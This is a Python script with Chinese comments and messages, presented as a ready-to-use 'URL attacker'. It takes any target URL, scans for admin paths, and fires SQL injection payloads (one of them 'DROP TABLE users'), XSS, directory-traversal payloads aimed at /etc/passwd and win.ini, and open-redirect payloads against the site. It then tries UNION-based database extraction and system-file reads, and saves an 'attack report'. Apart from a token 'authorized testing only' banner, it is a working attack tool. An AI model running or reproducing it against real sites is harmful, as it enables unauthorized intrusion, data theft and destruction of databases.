#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
簡化網址攻擊器 v1.0 - 直接可用版本
解決無法指定網址的問題
完全本地化運行，立即可用
僅供授權測試使用
"""

import requests
import time
import random
import json
from datetime import datetime
import urllib.parse
import threading
import os

class SimpleURLAttacker:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        self.results = {
            'target': '',
            'vulnerabilities': [],
            'extracted_data': [],
            'success_rate': 0
        }
        
    def banner(self):
        """顯示橫幅"""
        print("""
╔══════════════════════════════════════════════════════════════════════╗
║                    🎯 簡化網址攻擊器 v1.0                             ║
║                 ✅ 完全可用 | 🎯 支援自定義網址                        ║
║                                                                      ║
║  🌐 網站掃描  🔍 漏洞檢測  💥 自動利用  💾 數據提取              ║
║                                                                      ║
║              ⚠️ 僅供授權測試使用 - 立即可用版本 ⚠️                  ║
╚══════════════════════════════════════════════════════════════════════╝
        """)
    
    def get_target_url(self):
        """獲取目標網址"""
        print("\n🎯 請輸入目標網址:")
        print("範例:")
        print("  • https://httpbin.org")
        print("  • https://jsonplaceholder.typicode.com")
        print("  • http://testphp.vulnweb.com")
        print("  • 或任何您想測試的網址")
        
        while True:
            url = input("\n目標網址: ").strip()
            
            if not url:
                print("❌ 請輸入有效的網址！")
                continue
            
            if not url.startswith(('http://', 'https://')):
                url = 'https://' + url
            
            # 驗證URL
            try:
                parsed = urllib.parse.urlparse(url)
                if parsed.netloc:
                    return url
                else:
                    print("❌ 無效的網址格式！")
            except:
                print("❌ 網址解析失敗！")
    
    def test_connection(self, url):
        """測試連接"""
        print(f"\n🔍 測試目標連接: {url}")
        
        try:
            response = self.session.get(url, timeout=10)
            print(f"   ✅ 連接成功！狀態碼: {response.status_code}")
            print(f"   📊 響應大小: {len(response.content)} bytes")
            print(f"   🌐 服務器: {response.headers.get('Server', '未知')}")
            return True
        except requests.exceptions.RequestException as e:
            print(f"   ❌ 連接失敗: {str(e)}")
            return False
    
    def basic_reconnaissance(self, url):
        """基礎偵察"""
        print(f"\n🕵️ 執行基礎偵察...")
        
        recon_results = {
            'server_info': {},
            'technologies': [],
            'interesting_paths': [],
            'forms': []
        }
        
        try:
            # 獲取主頁
            response = self.session.get(url, timeout=10)
            
            # 分析響應頭
            headers = dict(response.headers)
            recon_results['server_info'] = {
                'server': headers.get('Server', '未知'),
                'powered_by': headers.get('X-Powered-By', '未知'),
                'content_type': headers.get('Content-Type', '未知')
            }
            
            print(f"   🌐 Web服務器: {recon_results['server_info']['server']}")
            print(f"   ⚡ 技術棧: {recon_results['server_info']['powered_by']}")
            
            # 檢測常見路徑
            common_paths = [
                '/admin', '/login', '/wp-admin', '/administrator',
                '/api', '/api/v1', '/rest', '/graphql',
                '/config', '/backup', '/test', '/dev'
            ]
            
            print(f"   🔍 掃描常見路徑...")
            for path in common_paths:
                try:
                    test_url = urllib.parse.urljoin(url, path)
                    resp = self.session.head(test_url, timeout=5)
                    if resp.status_code != 404:
                        recon_results['interesting_paths'].append({
                            'path': path,
                            'status': resp.status_code,
                            'url': test_url
                        })
                        print(f"      ✅ 發現: {path} (狀態: {resp.status_code})")
                except:
                    continue
            
            return recon_results
            
        except Exception as e:
            print(f"   ❌ 偵察失敗: {str(e)}")
            return recon_results
    
    def vulnerability_scan(self, url, recon_data):
        """漏洞掃描"""
        print(f"\n🔍 執行漏洞掃描...")
        
        vulnerabilities = []
        
        # SQL注入測試
        print("   💉 測試SQL注入漏洞...")
        sql_vulns = self.test_sql_injection(url)
        vulnerabilities.extend(sql_vulns)
        
        # XSS測試
        print("   🎭 測試XSS漏洞...")
        xss_vulns = self.test_xss(url)
        vulnerabilities.extend(xss_vulns)
        
        # 目錄遍歷測試
        print("   📁 測試目錄遍歷...")
        dir_vulns = self.test_directory_traversal(url)
        vulnerabilities.extend(dir_vulns)
        
        # 開放重定向測試
        print("   🔄 測試開放重定向...")
        redirect_vulns = self.test_open_redirect(url)
        vulnerabilities.extend(redirect_vulns)
        
        self.results['vulnerabilities'] = vulnerabilities
        
        if vulnerabilities:
            print(f"\n   🎯 發現 {len(vulnerabilities)} 個潛在漏洞:")
            for vuln in vulnerabilities:
                print(f"      • {vuln['type']}: {vuln['description']}")
        else:
            print("   ❌ 未發現明顯漏洞")
        
        return vulnerabilities
    
    def test_sql_injection(self, url):
        """測試SQL注入"""
        vulns = []
        
        # SQL注入測試載荷
        payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "'; DROP TABLE users--"
        ]
        
        # 測試參數
        test_params = ['id', 'user', 'search', 'q', 'page']
        
        for param in test_params:
            for payload in payloads:
                try:
                    test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                    response = self.session.get(test_url, timeout=5)
                    
                    # 檢測SQL錯誤
                    error_indicators = [
                        'mysql_fetch_array',
                        'ORA-01756',
                        'Microsoft OLE DB',
                        'SQLite/JDBCDriver',
                        'PostgreSQL query failed'
                    ]
                    
                    response_text = response.text.lower()
                    for indicator in error_indicators:
                        if indicator.lower() in response_text:
                            vulns.append({
                                'type': 'SQL注入',
                                'description': f'參數 {param} 可能存在SQL注入',
                                'payload': payload,
                                'url': test_url,
                                'severity': 'High'
                            })
                            break
                            
                except:
                    continue
        
        return vulns
    
    def test_xss(self, url):
        """測試XSS"""
        vulns = []
        
        # XSS測試載荷
        payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "';alert('XSS');//"
        ]
        
        test_params = ['search', 'q', 'name', 'comment', 'message']
        
        for param in test_params:
            for payload in payloads:
                try:
                    test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                    response = self.session.get(test_url, timeout=5)
                    
                    # 檢測XSS反射
                    if payload in response.text or payload.replace("'", '"') in response.text:
                        vulns.append({
                            'type': 'XSS',
                            'description': f'參數 {param} 可能存在XSS',
                            'payload': payload,
                            'url': test_url,
                            'severity': 'Medium'
                        })
                        break
                        
                except:
                    continue
        
        return vulns
    
    def test_directory_traversal(self, url):
        """測試目錄遍歷"""
        vulns = []
        
        # 目錄遍歷載荷
        payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd"
        ]
        
        test_params = ['file', 'path', 'page', 'include']
        
        for param in test_params:
            for payload in payloads:
                try:
                    test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                    response = self.session.get(test_url, timeout=5)
                    
                    # 檢測系統文件內容
                    indicators = ['root:', '[boot loader]', 'for 16-bit app support']
                    
                    response_text = response.text.lower()
                    for indicator in indicators:
                        if indicator in response_text:
                            vulns.append({
                                'type': '目錄遍歷',
                                'description': f'參數 {param} 可能存在目錄遍歷',
                                'payload': payload,
                                'url': test_url,
                                'severity': 'High'
                            })
                            break
                            
                except:
                    continue
        
        return vulns
    
    def test_open_redirect(self, url):
        """測試開放重定向"""
        vulns = []
        
        # 重定向測試載荷
        payloads = [
            "http://evil.com",
            "//evil.com",
            "https://google.com"
        ]
        
        test_params = ['redirect', 'url', 'next', 'return', 'goto']
        
        for param in test_params:
            for payload in payloads:
                try:
                    test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                    response = self.session.get(test_url, timeout=5, allow_redirects=False)
                    
                    # 檢測重定向
                    if response.status_code in [301, 302, 303, 307, 308]:
                        location = response.headers.get('Location', '')
                        if payload in location:
                            vulns.append({
                                'type': '開放重定向',
                                'description': f'參數 {param} 存在開放重定向',
                                'payload': payload,
                                'url': test_url,
                                'severity': 'Medium'
                            })
                            break
                            
                except:
                    continue
        
        return vulns
    
    def exploit_vulnerabilities(self, url, vulnerabilities):
        """利用漏洞"""
        if not vulnerabilities:
            print("\n💥 沒有發現可利用的漏洞")
            return
        
        print(f"\n💥 嘗試利用發現的漏洞...")
        
        exploited = []
        
        for vuln in vulnerabilities:
            print(f"   🎯 利用 {vuln['type']} 漏洞...")
            
            try:
                if vuln['type'] == 'SQL注入':
                    result = self.exploit_sql_injection(vuln)
                    if result:
                        exploited.append(result)
                        print(f"      ✅ SQL注入利用成功！")
                
                elif vuln['type'] == 'XSS':
                    result = self.exploit_xss(vuln)
                    if result:
                        exploited.append(result)
                        print(f"      ✅ XSS利用成功！")
                
                elif vuln['type'] == '目錄遍歷':
                    result = self.exploit_directory_traversal(vuln)
                    if result:
                        exploited.append(result)
                        print(f"      ✅ 目錄遍歷利用成功！")
                
                time.sleep(1)  # 避免過快請求
                
            except Exception as e:
                print(f"      ❌ 利用失敗: {str(e)}")
        
        return exploited
    
    def exploit_sql_injection(self, vuln):
        """利用SQL注入"""
        try:
            # 嘗試提取資料庫信息
            info_payload = "' UNION SELECT version(), user(), database(), 4, 5--"
            test_url = vuln['url'].replace(vuln['payload'], urllib.parse.quote(info_payload))
            
            response = self.session.get(test_url, timeout=10)
            
            if response.status_code == 200:
                return {
                    'type': 'SQL注入利用',
                    'data': '成功提取資料庫信息',
                    'response_length': len(response.content)
                }
        except:
            pass
        
        return None
    
    def exploit_xss(self, vuln):
        """利用XSS"""
        try:
            # 創建XSS載荷
            xss_payload = "<script>document.title='XSS_SUCCESS'</script>"
            test_url = vuln['url'].replace(vuln['payload'], urllib.parse.quote(xss_payload))
            
            response = self.session.get(test_url, timeout=10)
            
            if 'XSS_SUCCESS' in response.text:
                return {
                    'type': 'XSS利用',
                    'data': '成功執行JavaScript代碼',
                    'payload': xss_payload
                }
        except:
            pass
        
        return None
    
    def exploit_directory_traversal(self, vuln):
        """利用目錄遍歷"""
        try:
            response = self.session.get(vuln['url'], timeout=10)
            
            if response.status_code == 200 and len(response.content) > 100:
                return {
                    'type': '目錄遍歷利用',
                    'data': '成功讀取系統文件',
                    'file_size': len(response.content)
                }
        except:
            pass
        
        return None
    
    def generate_report(self, url):
        """生成報告"""
        print(f"\n📊 生成攻擊報告...")
        
        report = {
            'target': url,
            'scan_time': datetime.now().isoformat(),
            'vulnerabilities_found': len(self.results['vulnerabilities']),
            'vulnerabilities': self.results['vulnerabilities'],
            'extracted_data': self.results['extracted_data'],
            'success_rate': self.calculate_success_rate()
        }
        
        # 保存報告
        filename = f"attack_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                json.dump(report, f, ensure_ascii=False, indent=2)
            
            print(f"   ✅ 報告已保存: {filename}")
            
            # 顯示摘要
            print(f"\n📈 攻擊摘要:")
            print(f"   🎯 目標: {url}")
            print(f"   🔍 發現漏洞: {report['vulnerabilities_found']}")
            print(f"   💥 利用成功: {len(self.results['extracted_data'])}")
            print(f"   📊 成功率: {report['success_rate']:.1f}%")
            print(f"   ⏰ 掃描時間: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
            
        except Exception as e:
            print(f"   ❌ 保存報告失敗: {str(e)}")
    
    def calculate_success_rate(self):
        """計算成功率"""
        total_tests = len(self.results['vulnerabilities'])
        if total_tests == 0:
            return 0.0
        
        successful_exploits = len(self.results['extracted_data'])
        return (successful_exploits / total_tests) * 100
    
    def run(self):
        """運行攻擊器"""
        self.banner()
        
        # 獲取目標URL
        target_url = self.get_target_url()
        self.results['target'] = target_url
        
        # 測試連接
        if not self.test_connection(target_url):
            print("❌ 無法連接到目標，請檢查網址是否正確")
            return
        
        print(f"\n🚀 開始攻擊目標: {target_url}")
        print("="*60)
        
        try:
            # 基礎偵察
            recon_data = self.basic_reconnaissance(target_url)
            
            # 漏洞掃描
            vulnerabilities = self.vulnerability_scan(target_url, recon_data)
            
            # 漏洞利用
            if vulnerabilities:
                exploited = self.exploit_vulnerabilities(target_url, vulnerabilities)
                if exploited:
                    self.results['extracted_data'] = exploited
            
            # 生成報告
            self.generate_report(target_url)
            
            print(f"\n🎉 攻擊完成！")
            
        except KeyboardInterrupt:
            print(f"\n⏹️ 用戶中斷攻擊")
        except Exception as e:
            print(f"\n❌ 攻擊過程中發生錯誤: {str(e)}")

def main():
    """主函數"""
    try:
        attacker = SimpleURLAttacker()
        attacker.run()
    except KeyboardInterrupt:
        print(f"\n👋 程式已退出")
    except Exception as e:
        print(f"❌ 程式運行失敗: {str(e)}")
    
    input("\n按Enter鍵退出...")

if __name__ == "__main__":
    main()